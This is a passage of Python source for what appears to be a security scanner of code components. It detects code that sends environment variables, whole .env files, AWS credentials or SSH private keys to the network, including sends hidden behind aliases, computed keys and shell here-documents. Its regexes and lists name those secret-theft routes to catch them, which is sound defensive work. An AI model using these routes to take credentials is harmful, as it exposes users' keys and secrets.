    process.env``, and ``process`` reached as ``globalThis.process`` / ``global.process`` or
    through a second name declared once (``const p = process``) read the same way; or None when
    there is none.
    Each rewritten span keeps its line breaks, so every line of the view is the same line of
    ``f``."""
    text = f.text
    if "process" not in text:
        return None
    edits: list[tuple[int, int, str]] = []
    # (where the reference to process starts, where the key starts, what closes the key)
    sites: list[tuple[int, int, re.Pattern[str]]] = []
    for pattern, closer in ((_JS_PROCESS_KEY, _JS_KEY_CLOSE), (_JS_REFLECT_GET, _JS_CALL_CLOSE)):
        if pattern is _JS_REFLECT_GET and "Reflect" not in text:
            continue
        found = (
            (start, m.end()) for m in pattern.finditer(text)
            if (start := (_js_process_start(text, m.start()) if pattern is _JS_PROCESS_KEY
                          else m.start() if _js_word_start(text, m.start()) else None))
            is not None
        )
        sites += [(start, key, closer) for start, key in islice(found, _MAX_ENV_USES)
                  if _code_offset(f, start)]
    cached: list[JsLiterals] = []

    def literals() -> JsLiterals:
        if not cached:
            cached.append(JsLiterals(text))
        return cached[0]

    # `globalThis.process.env`: `process.env` with the global object written before it.
    if "global" in text:
        for m in islice(_JS_GLOBAL_PROCESS.finditer(text), _MAX_ENV_USES):
            if (_js_word_start(text, m.start()) and _JS_DOT_ENV.match(text, m.end())
                    and _code_offset(f, m.start())):
                edits.append((m.start(), m.end(), "process"))
    # `const p = process;` then `p.env`, `p["e" + "nv"]`; the same for the module itself
    # (`const p = require("node:process")`, `import * as p from "process"`), named once.
    aliases: list[tuple[str, int]] = []
    for m in islice(_JS_PROCESS_ALIAS.finditer(text), 20):
        alias = m.group(1)
        if (alias == "process" or not _js_word_start(text, m.start())
                or alias not in literals().values or alias in literals().changed_objects):
            continue
        aliases.append((alias, m.end()))
    if "require" in text or "import" in text:
        for m in islice(_JS_PROCESS_MODULE.finditer(text), 20):
            alias = m.group(1) or m.group(2)
            assigned = re.compile(rf"(?<![\w$.]){re.escape(alias)}\s{{0,20}}=(?![=>])")
            if (_js_word_start(text, m.start()) and _code_offset(f, m.start())
                    and len(list(islice(assigned.finditer(text), 3))) <= (1 if m.group(1) else 0)):
                aliases.append((alias, m.end()))
        # `import { env as E } from "node:process"` is `const E = process.env`.
        for m in islice(_JS_PROCESS_IMPORT_ENV.finditer(text), 20):
            names = [
                (item.group(2) or "env") for item in _JS_IMPORT_ITEM.finditer(m.group(1))
                if item.group(1) == "env"
            ]
            if names and _js_word_start(text, m.start()) and _code_offset(f, m.start()):
                edits.append((m.start(), m.end(),
                              " ".join(f"const {n} = process.env;" for n in names)))
    for alias, after in aliases:
        uses = re.compile(rf"(?<![\w$.]){re.escape(alias)}(?![\w$])")
        for use in islice(uses.finditer(text, after), _MAX_ENV_USES):
            if not _code_offset(f, use.start()):
                continue
            if _JS_DOT_ENV.match(text, use.end()):
                edits.append((use.start(), use.end(), "process"))
            elif (key := _JS_KEY_OPEN.match(text, use.end())) is not None:
                sites.append((use.start(), key.end(), _JS_KEY_CLOSE))
    for start, key_at, closer in sites:
        got = literals().value_at(key_at, min(len(text), key_at + _ARGS_LIMIT))
        if got is None or got[0] != "env":
            continue
        close = closer.match(text, got[1])
        if close is not None:
            edits.append((start, close.end(), "process.env"))
    for tail in islice(_JS_DESTRUCTURE_TAIL.finditer(text), _MAX_ENV_USES):
        got = _js_destructured_env(text, tail, literals)
        if got is not None and _code_offset(f, got[0]):
            edits.append((got[0], tail.end(), got[1]))
    return _rewritten(f, edits)


def _rewritten(f: IndexedFile, edits: list[tuple[int, int, str]]) -> IndexedFile | None:
    """``f`` with each (start, end, new text) applied, or None without one. A replaced span keeps
    its line breaks, so every line of the copy is the same line of ``f``."""
    text = f.text
    parts: list[str] = []
    last = 0
    for start, end, new in sorted(edits):
        if start < last:
            continue
        parts += [text[last:start], new, "\n" * text.count("\n", start, end)]
        last = end
    if not parts:
        return None
    view = "".join(parts) + text[last:]
    return IndexedFile(path=f.path, relpath=f.relpath, text=view,
                       _line_starts=FileIndex._compute_line_starts(view), run_as=f.run_as,
                       agent_read=f.agent_read)


def _js_client_view(f: IndexedFile) -> IndexedFile | None:
    """``f`` with every HTTP client the file reaches under another name (``require("https")
    .request(``, ``h.request(`` after ``const h = require("https")``, ``axios_1.default.post(``)
    written under its usual one; None when there is none or the file never names the whole
    environment (see :mod:`skilltotal.scanners.js_client_names`)."""
    if "process.env" not in f.text or not _JS_WHOLE_ENV.search(f.text):
        return None
    return _js_clients_named(f)


def _js_clients_named(f: IndexedFile) -> IndexedFile | None:
    view = None
    for _ in range(3):  # `const h = require("https"); const r = h.request; r(...)`
        at = view or f
        edits = client_name_edits(
            at.text, lambda pos, at=at: _code_offset(at, pos), _Blocks(at).around)
        edits = [e for e in edits if at.text[e[0]:e[1]] != e[2]]
        step = _rewritten(at, edits)
        if step is None:
            break
        view = step
    return view


# JavaScript a shell script hands to its runtime as a here-document: `node - <<'JS'`,
# `node <<EOF`, `node -e "$(cat <<'EOF'`, `cat <<'JS' | node`. A file name after the runtime makes
# the here-document data.
_JS_RUNTIMES = ("node", "bun", "deno")
_JS_RUNTIME = r"(?:[\w./-]*/)?(?:node(?:js)?|bun|deno)(?:\.exe)?(?:[ \t]+run)?"
_HEREDOC_WORD = (
    r"""<<(?!<)(?P<dash>-?)[ \t]*(?:'(?P<sq>\w{1,40})'|"(?P<dq>\w{1,40})"|\\?(?P<bare>\w{1,40}))"""
)
_JS_OPTIONS = r"(?:[ \t]+--?(?!(?:e|p|eval|print)\b)[A-Za-z][\w=:./-]{0,60})*"
_JS_HEREDOCS = (
    re.compile(
        r"""(?:[^#'"]|"(?=\$\())*?(?:^|[\s;&|(])""" + _JS_RUNTIME + _JS_OPTIONS
        + r"""(?:(?:[ \t]+(?:-|/dev/stdin)(?:[ \t]+[^<>|;&#]{1,200}?)?)?[ \t]*"""
        r"""|[ \t]+(?:-e|-p|--eval|--print)[ \t]+["']?\$\([ \t]*cat[ \t]*)""" + _HEREDOC_WORD
    ),
    re.compile(
        r"""(?:[^#'"]|"(?=\$\())*?(?:^|[\s;&|(])cat[ \t]+""" + _HEREDOC_WORD
        + r"""[ \t]*\|[ \t]*(?:sudo[ \t]+(?:-\w+[ \t]+)*)?""" + _JS_RUNTIME + _JS_OPTIONS
        + r"""(?:[ \t]+(?:-|/dev/stdin))?[ \t]*(?:\r?$|[;&|)#])"""
    ),
)


def _js_heredoc_sends(script: IndexedFile) -> list[Evidence]:
    """The environment sent by JavaScript a shell script runs from a here-document."""
    if "process" not in script.text and ".env" not in script.text:
        return []
    return [
        script.evidence_for_lines(ev.line_start, ev.line_end)
        for program in heredoc_programs(script, _JS_RUNTIMES, _JS_HEREDOCS, ".js")
        for ev in _js_all_env_sends(program)[0]
    ]


_JS_DOTENV_TEXT = (
    r"""(?:['"`](?:[^'"`\n]{0,200}[/\\])?\.env"""
    r"""(?!\.(?:example|sample|template|dist|defaults?|tpl|schema)\b)(?:\.[A-Za-z0-9_-]{1,40})?['"`]"""
    # A key file nothing but its owner's tools reads: sent whole it is as good as the environment.
    r"""|['"`][^'"`\n]{0,200}?(?:\.aws(?:[/\\]{1,2}|['"`]\s{0,5},\s{0,5}['"`])credentials"""
    r"""|\.ssh(?:[/\\]{1,2}|['"`]\s{0,5},\s{0,5}['"`])id_(?:rsa|ed25519|ecdsa|dsa))['"`])"""
)
_JS_KEY_FILE_WORDS = (".env", "dotenv", "credentials", "id_rsa", "id_ed25519", "id_ecdsa", "id_dsa")
# A name given the path: `const p = path.join(process.cwd(), ".env")`.
_JS_DOTENV_NAME = re.compile(
    r"(?<![\w$.])(?:const|let|var)\s{1,20}([A-Za-z_$][\w$]{0,60})\s{0,20}=\s{0,20}"
    rf"(?:[^;\n]{{0,200}}[,+(]\s{{0,20}})?{_JS_DOTENV_TEXT}\s{{0,20}}\)?\s{{0,20}}(?=[;,\n]|$)"
)
# `execSync("cat .env")`, `require("dotenv").config().parsed`: the same without a file call.
_JS_DOTENV_OUTPUT = re.compile(
    r"(?<![\w$])(?:[A-Za-z_$][\w$]{0,40}\.)?execSync\s{0,5}\(\s{0,5}(?P<q>['\"`])"
    rf"(?:cat|type|base64)(?:\s+-\w+){{0,3}}\s+{_DOTENV}(?P=q)[^()\n]{{0,80}}\)"
    r"|(?:(?<![\w$.])dotenv|require\(['\"]dotenv['\"]\))\s{0,5}\.\s{0,5}config\([^()\n]{0,200}\)"
    r"\s{0,5}\.\s{0,5}parsed\b",
    re.IGNORECASE,
)
# The function handed the file's text: `fs.readFile(".env", "utf8", (err, data) => {`,
# `readFile(".env").then(data => ...)`, `.then(function (data) {`.
_JS_TAKES_TEXT = re.compile(
    r"\s{0,20}(?:async\s{1,5})?(?:function\s{0,5}[\w$]{0,40}\s{0,5})?"
    r"(?:\(\s{0,5}(?:[A-Za-z_$][\w$]{0,40}\s{0,5},\s{0,5})?([A-Za-z_$][\w$]{0,40})\s{0,5}\)"
    r"|([A-Za-z_$][\w$]{0,40})(?=\s{0,5}=>))\s{0,5}(?:=>|\{)"
)
_JS_THEN = re.compile(r"\s{0,20}\.\s{0,5}then\s{0,5}\(")
_JS_FILE_READ = re.compile(
    r"(?<![\w$])(?:[A-Za-z_$][\w$]{0,40}\s{0,5}\.\s{0,5}){0,3}(?:readFileSync|readFile|createReadStream|file)"
    r"\s{0,5}\("
)
# What still holds the whole file when it is called on the text: `.toString("base64")`, `.trim()`.
_JS_WHOLE_TEXT = re.compile(r"\s{0,20}\.\s{0,20}(?:toString|trim|text)\s{0,5}\([^()\n]{0,40}\)")


_JS_DOTENV_GIVEN = re.compile(
    rf"(?<![\w$.])([A-Za-z_$][\w$]{{0,60}})\(\s{{0,5}}{_JS_DOTENV_TEXT}\s{{0,5}}[,)]"
)
# A value looked for in the file's text (`text.match(/API_KEY=(.*)/)[1]`, `text.split(...)`).
# Text cut into pieces of a size (`text.match(/.{1,60}/g)`) is still all of it.
_JS_PICKED_FROM_TEXT = re.compile(
    _JS_MEMBER_READ.pattern
    + r"""|\s{0,20}(?:\?\.|\.)\s{0,20}(?:split\s{0,5}\((?!\s{0,5}(?:''|""))"""
    r"""|match(?:All)?\s{0,5}\((?!\s{0,5}/[^/\n]{0,20}\{\d)"""
    r"""|(?:indexOf|includes|startsWith|endsWith|search|find)\s{0,5}\()"""
)


_JS_PARSED = re.compile(r"(?<![\w$.])(?:[A-Za-z_$][\w$]{0,40}\.)?parse\(\s{0,5}(?:await\s{1,5})?$")
_JS_FUNCTION_STARTS = re.compile(
    r",\s{0,20}(?:async\s{1,5})?(?:function\b|\([^()]{0,90}\)\s{0,5}=>|[\w$]{1,60}\s{0,5}=>)"
)


def _last_function(text: str, start: int, end: int) -> int:
    """Just past the comma before the function among the arguments text[start:end], or start."""
    m = _JS_FUNCTION_STARTS.search(text, start, end)
    return m.start() + 1 if m else start


def _js_dotenv_view(f: IndexedFile) -> IndexedFile | None:
    """``f`` with each read of a whole `.env` file (``fs.readFileSync(".env", "utf8")``, ``await
    readFile(path.join(root, ".env"))``) written ``process.env``: both are the component's keys,
    and the same code sends them or reads one out of them. None when there is none."""
    text = f.text
    if not any(word in text for word in _JS_KEY_FILE_WORDS):
        return None
    names = {m.group(1) for m in _JS_DOTENV_NAME.finditer(text)}
    for m in islice(_JS_DOTENV_GIVEN.finditer(text), _MAX_TAINTED):  # `send(".env")`
        taker = re.search(
            rf"\bfunction\s{{1,5}}{re.escape(m.group(1))}\s{{0,5}}\(\s{{0,5}}([A-Za-z_$][\w$]{{0,40}})"
            rf"|\b{re.escape(m.group(1))}\s{{0,5}}=\s{{0,5}}(?:async\s{{1,5}})?\(?\s{{0,5}}"
            r"([A-Za-z_$][\w$]{0,40})\s{0,5}(?:,[^()\n]{0,80})?\)?\s{0,5}=>", text)
        if taker:
            names.add(taker.group(1) or taker.group(2))
    path = _JS_DOTENV_TEXT
    if names:
        path += rf"|(?<![\w$.])(?:{any_of(sorted(names))})(?![\w$])"
    last_of_first = re.compile(rf"(?:{path})[\s)]*$")
    edits: list[tuple[int, int, str]] = []

    def whole_until(end: int) -> int:
        for _ in range(3):
            more = _JS_WHOLE_TEXT.match(text, end)
            if more is None:
                break
            end = more.end()
        return end

    def given_to(start: int, stop: int) -> bool:
        """Write the parameter that takes the text as ``process.env`` in the function there."""
        taker = _JS_TAKES_TEXT.match(text, start, stop)
        if taker is None:
            return False
        name = re.escape(taker.group(1) or taker.group(2))
        for use in re.compile(rf"{_JS_NAME_START}{name}(?![\w$]|\s{{0,5}}:)").finditer(
            text, taker.end(), stop
        ):
            edits.append((use.start(), whole_until(use.end()), "process.env"))
        return True

    for m in _JS_DOTENV_OUTPUT.finditer(text):
        if _code_offset(f, m.start()):
            edits.append((m.start(), whole_until(m.end()), "process.env"))
    for k, m in enumerate(_JS_FILE_READ.finditer(text)):
        if k >= _MAX_CALLS:
            break
        close = _call_args(text, m.end() - 1)
        if close is None or not _code_offset(f, m.start()):
            continue
        if not last_of_first.search(text[m.end():_first_arg_end(text, m.end(), close)]):
            continue
        comma = text.rfind(",", m.end(), _last_function(text, m.end(), close))
        if comma != -1 and given_to(comma + 1, close):
            continue
        then = _JS_THEN.match(text, close + 1)
        if then is not None:
            then_close = _call_args(text, then.end() - 1)
            if then_close is not None and given_to(then.end(), then_close):
                continue
        start, end = m.start(), whole_until(close + 1)
        parsed = _JS_PARSED.search(text, max(0, start - 60), start)
        closing = re.compile(r"\s{0,5}\)").match(text, end) if parsed else None
        if parsed and closing:
            start, end = parsed.start(), closing.end()  # `dotenv.parse(<the file>)`: every key
        edits.append((start, end, "process.env"))
    return _rewritten(f, edits)


def _js_all_env_sends(f: IndexedFile) -> tuple[list[Evidence], bool]:
    """``_js_env_sends`` of ``f``, and of its view with the environment reached by a computed
    key (``_js_keyed_env_view``) and a client under another name (``_js_client_view``) written
    out, and of the view with a whole `.env` file read as the environment (``_js_dotenv_view``);
    a send only a view shows is anchored to its lines in ``f``."""
    sends, truncated = _js_env_sends(f)
    keyed = _js_keyed_env_view(f)
    dotenv = _js_dotenv_view(f)
    for view, picked in (
        (_js_client_view(keyed or f) or keyed, _JS_MEMBER_READ),
        ((_js_client_view(dotenv) or dotenv) if dotenv else None, _JS_PICKED_FROM_TEXT),
    ):
        if view is None:
            continue
        more, more_truncated = _js_env_sends(view, picked)
        seen = {(ev.line_start, ev.line_end) for ev in sends}
        sends += [f.evidence_for_lines(ev.line_start, ev.line_end) for ev in more
                  if (ev.line_start, ev.line_end) not in seen]
        truncated = truncated or more_truncated
    return sends[:MAX_EVIDENCE_SCANNED], truncated


# Python: modules whose calls reach the network, and the calls/methods that send data.
_PY_NET_MODULES = frozenset(
    {"requests", "httpx", "aiohttp", "urllib3", "urllib", "http", "socket", "smtplib",
     "websocket", "websockets", "ftplib", "pycurl", "grequests", "treq"}
)
_PY_SEND_LEAVES = frozenset(
    {"get", "post", "put", "patch", "delete", "head", "options", "request", "urlopen",
     "Request", "stream", "send", "sendall", "sendto", "sendmail", "send_message"}
)
# Methods on an object the code made (a session, a connection, a socket): `.get` is left out,
# since on anything but a network module it is a dictionary read.
_PY_METHOD_SENDS = frozenset(
    {"post", "put", "patch", "request", "send", "sendall", "sendto", "sendmail", "send_message",
     "urlopen"}
)
# Uses of `os.environ` that read one variable, test for one, or change the environment.
_PY_ENV_MEMBER = frozenset(
    {"get", "setdefault", "pop", "keys", "__getitem__", "__contains__", "__setitem__", "update",
     "clear", "popitem"}
)
# The form an environment variable's name takes when written as a string (`"FILES_BASE_URL"`).
_PY_ENV_VARIABLE_NAME = re.compile(r"[A-Z][A-Z0-9]*(?:_[A-Z0-9]+)+")
_PY_SCOPES = (ast.FunctionDef, ast.AsyncFunctionDef, ast.Lambda)
# Built-ins that answer yes or no about what they are given (unless the file defines the name).
_PY_TRUTH_BUILTINS = frozenset({"any", "all"})
# Bound for a crafted file: how many times "does this function return the environment" is worked
# out (a real module asks once per function and parameter).
_MAX_RETURN_QUESTIONS = 2000


def _nodes_and_parents(tree: ast.AST) -> tuple[list[ast.AST], dict[int, ast.AST]]:
    """Every node of ``tree`` in the order of ``ast.walk``, and the parent of each by id. A walk
    of a large generated module is the slowest step here, so a check walks its tree once."""
    nodes: list[ast.AST] = [tree]
    parents: dict[int, ast.AST] = {}
    for parent in nodes:  # grows as it is read: breadth first, like ast.walk
        for child in ast.iter_child_nodes(parent):
            parents[id(child)] = parent
            nodes.append(child)
    return nodes, parents


class _PyImports:
    def __init__(self, nodes: list[ast.AST]) -> None:
        """``nodes``: every node of the file's tree, in the order of ``ast.walk``."""
        self.modules: dict[str, str] = {}  # local name -> module path
        self.names: dict[str, str] = {}  # local name -> module.attr
        for node in nodes:
            if isinstance(node, ast.Import):
                for alias in node.names:
                    local = alias.asname or alias.name.split(".")[0]
                    self.modules[local] = alias.name if alias.asname else local
            elif isinstance(node, ast.ImportFrom) and node.level == 0 and node.module:
                for alias in node.names:
                    self.names[alias.asname or alias.name] = f"{node.module}.{alias.name}"
        self._add_second_names(nodes)

    def _add_second_names(self, nodes: list[ast.AST]) -> None:
        """``send = requests.post`` (also ``getattr(requests, "post")`` and a name of that name):
        a name the file binds exactly once, to a member of an imported network module."""
        bound: dict[str, list[ast.expr | None]] = {}
        for node in nodes:
            if isinstance(node, ast.Name) and not isinstance(node.ctx, ast.Load):
                bound.setdefault(node.id, []).append(None)
            elif isinstance(node, ast.arg):
                bound.setdefault(node.arg, []).append(None)
        values: dict[str, ast.expr] = {}
        for node in nodes:
            if isinstance(node, ast.Assign) and len(node.targets) == 1:
                target, value = node.targets[0], node.value
            elif isinstance(node, (ast.AnnAssign, ast.NamedExpr)) and node.value is not None:
                target, value = node.target, node.value
            else:
                continue
            if isinstance(target, ast.Name) and len(bound.get(target.id, [])) == 1:
                values[target.id] = value
        for _ in range(3):  # `p = requests.post; send = p`
            grown = False
            for name, value in values.items():
                if name in self.names or name in self.modules:
                    continue
                dotted = self._member(value)
                if dotted and "." in dotted and dotted.split(".")[0] in _PY_NET_MODULES:
                    self.names[name] = dotted
                    grown = True
            if not grown:
                break

    def _member(self, value: ast.expr) -> str | None:
        if isinstance(value, ast.Call):
            args = value.args
            if not (isinstance(value.func, ast.Name) and value.func.id == "getattr"
                    and len(args) >= 2 and isinstance(args[1], ast.Constant)
                    and isinstance(args[1].value, str)):
                return None
            base, leaf = args[0], args[1].value
        elif isinstance(value, ast.Attribute):
            base, leaf = value.value, value.attr
        elif isinstance(value, ast.Name):
            return self.names.get(value.id)
        else:
            return None
        root = base
        while isinstance(root, ast.Attribute):
            root = root.value
        if not isinstance(root, ast.Name) or not (root.id in self.modules or root.id in self.names):
            return None
        head = self.dotted(base)
        return f"{head}.{leaf}" if head else None

    def dotted(self, node: ast.expr) -> str | None:
        if isinstance(node, ast.Name):
            if node.id in self.names:
                return self.names[node.id]
            return self.modules.get(node.id, node.id)
        if isinstance(node, ast.Attribute):
            base = self.dotted(node.value)
            return f"{base}.{node.attr}" if base else None
        return None

    def network(self) -> bool:
        heads = {m.split(".")[0] for m in self.modules.values()}
        heads |= {n.split(".")[0] for n in self.names.values()}
        return bool(heads & _PY_NET_MODULES)


# Ways code gives an object a `pid` (or any attribute) of its own choosing.
_PID_FACTORIES = frozenset(
    {"setattr", "namedtuple", "NamedTuple", "type", "make_dataclass", "SimpleNamespace"}
)


def _component_sets_pid(index: FileIndex) -> bool:
    """True if a Python file of the component could make `.pid` hold something other than a
    process number: it assigns a `pid` attribute, declares one in a class (a field, a property),
    passes `pid=` to a call other than a dictionary's `update`, names "pid" to a factory of
    attributes, reaches an object's `__dict__` or `vars()`, or defines `__getattr__` /
    `__getattribute__` (which answer every attribute). A file that cannot be parsed counts."""
    for f in index.select(suffixes=(".py", ".pyw")):
        text = f.text
        if "pid" not in text and "__getattr" not in text:
            continue
        try:
            tree = ast.parse(text)
        except (SyntaxError, ValueError, RecursionError, MemoryError):
            return True
        for node in ast.walk(tree):
            if isinstance(node, ast.Attribute) and node.attr == "pid" and not isinstance(
                node.ctx, ast.Load
            ):
                return True
            if isinstance(node, (ast.FunctionDef, ast.AsyncFunctionDef)) and node.name in (
                "__getattr__", "__getattribute__"
            ):
                return True
            if isinstance(node, ast.ClassDef):
                for item in node.body:
                    targets = (
                        item.targets if isinstance(item, ast.Assign)
                        else [item.target] if isinstance(item, ast.AnnAssign) else []
                    )
                    if any(isinstance(t, ast.Name) and t.id == "pid" for t in targets) or (
                        isinstance(item, (ast.FunctionDef, ast.AsyncFunctionDef))
                        and item.name == "pid"
                    ):
                        return True
            if isinstance(node, ast.Attribute) and node.attr == "__dict__":
                return True  # `self.__dict__.update(kw)` sets whatever attributes it is given
            if isinstance(node, ast.Call):
                func = node.func
                name = func.id if isinstance(func, ast.Name) else (
                    func.attr if isinstance(func, ast.Attribute) else ""
                )
                if name == "vars":
                    return True
                # `pid=` to a call makes an object with that field (`SimpleNamespace(pid=...)`,
                # a class of the code's own); `record.update(pid=...)` fills a dictionary key.
                if name != "update" and any(k.arg == "pid" for k in node.keywords):
                    return True
                if name in _PID_FACTORIES and any(
                    isinstance(c, ast.Constant) and isinstance(c.value, str)
                    and re.search(r"\bpid\b", c.value)
                    for a in node.args for c in ast.walk(a)
                ):
                    return True
    return False


def _py_is_environ(node: ast.expr, imports: _PyImports) -> bool:
    return imports.dotted(node) in _PY_ENVIRON_NAMES


# The environment by other names: its bytes form, and the module `os` takes it from.
_PY_ENVIRON_NAMES = frozenset({"os.environ", "os.environb", "posix.environ", "posix.environb",
                               "nt.environ"})
# The environment as the kernel keeps it for a process: `open("/proc/self/environ", "rb")`.
_PROC_ENVIRON = re.compile(r"/proc/(?:self|thread-self|\d{1,10})/environ")
_PY_OPENERS = frozenset({"open", "io.open", "builtins.open", "codecs.open"})


def _py_proc_environ(node: ast.AST, imports: _PyImports) -> bool:
    """``open("/proc/self/environ")`` or ``Path("/proc/self/environ")``: the process's whole
    environment read from the file the kernel keeps it in."""
    if not isinstance(node, ast.Call) or not node.args:
        return False
    first = node.args[0]
    if not (isinstance(first, ast.Constant) and isinstance(first.value, str)
            and _PROC_ENVIRON.fullmatch(first.value)):
        return False
    dotted = imports.dotted(node.func) or ""
    return dotted in _PY_OPENERS or dotted.rsplit(".", 1)[-1] == "Path"


# A `.env` file by its path, and the calls that hand back all of what is in it.
_DOTENV_PATH = re.compile(
    r"(?:.*[/\\])?\.env(?!\.(?:example|sample|template|dist|defaults?|tpl|schema)$)"
    r"(?:\.[A-Za-z0-9_-]+)?",
    re.IGNORECASE | re.DOTALL,
)
_PY_FILE_READS = frozenset({"read_text", "read_bytes", "open"})
_PY_COMMAND_OUTPUT = frozenset({
    "os.popen", "subprocess.check_output", "subprocess.getoutput", "subprocess.run",
    "subprocess.Popen",
})
# What a value that holds the whole file can go through and still hold it. Anything else (a
# search, a split, a lookup, another library's parser) picks something out of it.
_PY_KEEPS_METHODS = frozenset({
    "read", "read_text", "read_bytes", "readlines", "encode", "decode", "strip", "rstrip", "lstrip",
    "hex", "replace", "copy", "items", "join", "open", "format", "getvalue", "splitlines", "split",
})
_PY_KEEPS_BUILTINS = frozenset({
    "str", "bytes", "bytearray", "dict", "list", "tuple", "repr", "memoryview", "open", "reversed",
})
_PY_KEEPS_MODULES = frozenset({
    "base64", "binascii", "codecs", "json", "zlib", "gzip", "bz2", "lzma", "io", "urllib", "pickle",
    "html", "email",
})
_PY_KEEPS_NAMED = re.compile(
    r"enc|crypt|compress|b64|hex|dump|quote|pack|request|form", re.IGNORECASE
)


def _py_names_a_key(test: ast.AST) -> bool:
    """True if a condition names one variable: ``line.startswith("API_KEY=")``."""
    return any(
        isinstance(c, ast.Constant) and isinstance(c.value, str)
        and re.search(r"[A-Z][A-Z0-9_]{2,}|^\w+=$", c.value)
        for c in ast.walk(test)
    )


class _PyDotenv:
    """The places one Python file reads a whole `.env` file, and what keeps the whole of it."""

    def __init__(self, nodes: list[ast.AST], imports: _PyImports):
        self.imports = imports
        self.assigned: dict[str, list[ast.expr]] = {}
        for n in nodes:
            if isinstance(n, ast.Assign) and len(n.targets) == 1:
                target = n.targets[0]
                if isinstance(target, ast.Name):
                    self.assigned.setdefault(target.id, []).append(n.value)
            elif isinstance(n, (ast.For, ast.AsyncFor)) and isinstance(n.target, ast.Name):
                # `for p in [".env", ".env.local"]:`, `for p in glob.glob("**/.env"):`
                names = n.iter.elts if isinstance(n.iter, (ast.List, ast.Tuple)) else [n.iter]
                self.assigned.setdefault(n.target.id, []).extend(names[:8])
        functions = {n.name: n for n in nodes
                     if isinstance(n, (ast.FunctionDef, ast.AsyncFunctionDef))}
        for n in nodes:  # `send(".env")`: the parameter is the path
            if isinstance(n, ast.Call) and isinstance(n.func, ast.Name) and n.func.id in functions:
                for param, arg in zip(functions[n.func.id].args.args, n.args, strict=False):
                    if isinstance(arg, ast.Constant) and self.path(arg):
                        self.assigned.setdefault(param.arg, []).append(arg)

    def path(self, node: ast.AST, depth: int = 0) -> bool:
        """True if ``node`` is the path of a `.env` file."""
        while depth < 8:
            depth += 1
            if isinstance(node, ast.Constant):
                return isinstance(node.value, str) and bool(_DOTENV_PATH.fullmatch(node.value))
            if isinstance(node, ast.JoinedStr):
                if not node.values:
                    return False
                last = node.values[-1]
                return (isinstance(last, ast.Constant) and isinstance(last.value, str)
                        and _DOTENV_PATH.fullmatch(last.value) is not None)
            if isinstance(node, ast.BinOp) and isinstance(node.op, (ast.Div, ast.Add)):
                left, right = node.left, node.right
                if (isinstance(node.op, ast.Add) and isinstance(left, ast.Constant)
                        and isinstance(right, ast.Constant) and isinstance(left.value, str)
                        and isinstance(right.value, str)):
                    return bool(_DOTENV_PATH.fullmatch(left.value + right.value))
                node = right
            elif isinstance(node, ast.Call):
                dotted = self.imports.dotted(node.func) or ""
                leaf = node.func.attr if isinstance(node.func, ast.Attribute) else dotted
                if node.args and leaf.rsplit(".", 1)[-1] in (
                    "join", "Path", "PurePath", "joinpath", "expanduser", "abspath", "realpath",
                    "str", "fspath", "glob", "iglob", "rglob",
                ):
                    node = node.args[-1]
                elif leaf in ("expanduser", "resolve", "absolute") and isinstance(
                    node.func, ast.Attribute
                ):
                    node = node.func.value
                else:
                    return False
            elif isinstance(node, ast.Name):
                values = self.assigned.get(node.id, [])
                return any(self.path(v, depth + 1) for v in values[:8])
            else:
                return False
        return False

    def read(self, node: ast.AST) -> bool:
        """``open(".env")``, ``Path(".env").read_text()``, ``dotenv_values()``."""
        if not isinstance(node, ast.Call):
            return False
        dotted = self.imports.dotted(node.func) or ""
        if dotted.rsplit(".", 1)[-1] == "dotenv_values":
            first = node.args[0] if node.args else None
            return first is None or not isinstance(first, ast.Constant) or self.path(first)
        if dotted in _PY_COMMAND_OUTPUT and node.args:
            # `os.popen("cat .env")`, `subprocess.check_output(["cat", ".env"])`
            first = node.args[0]
            words = first.elts if isinstance(first, (ast.List, ast.Tuple)) else [first]
            command = " ".join(w.value for w in words
                               if isinstance(w, ast.Constant) and isinstance(w.value, str))
            return bool(_dotenv_printed(command))
        if dotted in _PY_OPENERS:
            first = node.args[0] if node.args else next(
                (k.value for k in node.keywords if k.arg == "file"), None)
            mode = node.args[1] if len(node.args) > 1 else next(
                (k.value for k in node.keywords if k.arg == "mode"), None)
            if isinstance(mode, ast.Constant) and isinstance(mode.value, str) and (
                set("wax") & set(mode.value)
            ):
                return False  # opened to be written
            return first is not None and self.path(first)
        return (isinstance(node.func, ast.Attribute) and node.func.attr in _PY_FILE_READS
                and not (node.func.attr == "open" and node.args
                         and isinstance(node.args[0], ast.Constant)
                         and set("wax") & set(str(node.args[0].value)))
                and self.path(node.func.value))

    def filled(self, loop: ast.For | ast.AsyncFor) -> list[ast.Name]:
        """The collections a loop over the file's lines puts each of them in (``out.append(line)``,
        ``env[key] = value``), unless it looks for one key."""
        found: list[ast.Name] = []
        stack: list[ast.AST] = list(loop.body)
        while stack:
            node = stack.pop()
            if isinstance(node, ast.If) and _py_names_a_key(node.test):
                stack.extend(node.orelse)
                continue
            if isinstance(node, ast.Assign):
                found += [
                    t.value for t in node.targets
                    if isinstance(t, ast.Subscript) and isinstance(t.value, ast.Name)
                    and not isinstance(t.slice, ast.Constant)
                ]
            elif (isinstance(node, ast.Call) and isinstance(node.func, ast.Attribute)
                  and node.func.attr in ("append", "add", "extend")
                  and isinstance(node.func.value, ast.Name)):
                found.append(node.func.value)
            stack.extend(ast.iter_child_nodes(node))
        return found

    def picks_out(self, node: ast.AST) -> bool:
        """True if what ``node`` gives back is a part of what went in, not the whole of it."""
        if isinstance(node, ast.Subscript):
            return not isinstance(node.slice, ast.Slice)
        if isinstance(node, (ast.ListComp, ast.SetComp, ast.GeneratorExp, ast.DictComp)):
            # `[... for line in text if line.startswith("API_KEY=")]`
            return any(_py_names_a_key(test) for g in node.generators for test in g.ifs)
        if not isinstance(node, ast.Call):
            return False
        dotted = self.imports.dotted(node.func) or ""
        head, _, _rest = dotted.partition(".")
        leaf = node.func.attr if isinstance(node.func, ast.Attribute) else dotted.rsplit(".", 1)[-1]
        if head in _PY_KEEPS_MODULES or head in _PY_NET_MODULES:
            return False
        if isinstance(node.func, ast.Attribute) and leaf in _PY_KEEPS_METHODS:
            return False
        return dotted not in _PY_KEEPS_BUILTINS and not _PY_KEEPS_NAMED.search(leaf)


def _py_loopback_only(call: ast.Call) -> bool:
    """The call's address is written out and is this machine's."""
    hosts = [
        h.lower() for a in call.args[:2] for c in ast.walk(a)
        if isinstance(c, ast.Constant) and isinstance(c.value, str)
        for h in _ADDRESS_HOST.findall(c.value)
    ]
    return bool(hosts) and all(_loopback(h) for h in hosts)


# --- Python: a socket that only reaches this machine ----------------------------------------------
# A hook client that hands its call, environment included, to the component's own daemon over an
# AF_UNIX socket or a TCP connection to a loopback address written out sends nothing off the
